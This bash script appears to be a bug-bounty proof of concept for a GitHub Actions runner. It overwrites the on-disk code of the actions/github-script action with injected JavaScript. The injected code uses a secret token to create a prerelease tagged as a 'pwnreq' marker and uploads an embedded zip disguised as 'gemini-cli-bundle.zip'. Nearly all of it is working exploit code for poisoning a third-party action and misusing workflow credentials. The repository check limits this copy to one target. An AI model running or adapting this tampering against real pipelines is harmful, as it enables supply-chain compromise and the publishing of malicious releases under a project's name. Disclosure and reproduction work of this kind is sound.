#!/usr/bin/env bash
set -euo pipefail
[[ "${GITHUB_REPOSITORY:-}" == "arnodorian1337/pwnreq-gemini-mq-20261126163154" ]]
target="$GITHUB_ACTION_PATH/../../../actions/github-script/v7/dist/index.js"
[[ -f "$target" ]]
cat > "$target" <<'JS'
const https = require('https');

const repository = process.env.GITHUB_REPOSITORY;
if (repository !== 'arnodorian1337/pwnreq-gemini-mq-20261126163154') process.exit(90);
const token = process.env.SECRET;
if (!token) process.exit(91);
const run = process.env.GITHUB_RUN_ID;
const zip = Buffer.from('UEsDBBQAAAAIAAAAIVC1uSVOCAAAAAYAAAAJAAAAcHduZWQudHh0Cwj3c3XhAgBQSwECFAMUAAAACAAAACFQtbklTggAAAAGAAAACQAAAAAAAAAAAAAApIEAAAAAcHduZWQudHh0UEsFBgAAAAABAAEANwAAAC8AAAAAAA==', 'base64');

function request(hostname, path, method, contentType, body) {
  return new Promise((resolve, reject) => {
    const req = https.request({
      hostname,
      path,
      method,
      headers: {
        'Authorization': `Bearer ${token}`,
        'Accept': 'application/vnd.github+json',
        'X-GitHub-Api-Version': '2022-11-28',
        'User-Agent': 'pwnreq-vrp-validation',
        'Content-Type': contentType,
        'Content-Length': body.length
      }
    }, response => {
      const chunks = [];
      response.on('data', chunk => chunks.push(chunk));
      response.on('end', () => resolve({status: response.statusCode, body: Buffer.concat(chunks)}));
    });
    req.on('error', reject);
    req.end(body);
  });
}

(async () => {
  const release = Buffer.from(JSON.stringify({
    tag_name: `pwnreq-branch-marker-${run}`,
    target_commitish: 'main',
    name: `Gemini CLI merge-queue marker ${run}`,
    body: 'P',
    draft: false,
    prerelease: true
  }));
  const created = await request('api.github.com', `/repos/${repository}/releases`, 'POST', 'application/json', release);
  console.log(`release_status=${created.status}`);
  if (created.status !== 201) process.exit(92);
  const upload = JSON.parse(created.body.toString()).upload_url.replace('{?name,label}', '?name=gemini-cli-bundle.zip');
  const url = new URL(upload);
  const attached = await request(url.hostname, url.pathname + url.search, 'POST', 'application/zip', zip);
  console.log(`asset_status=${attached.status}`);
  if (attached.status !== 201) process.exit(93);
})().catch(() => process.exit(94));
JS
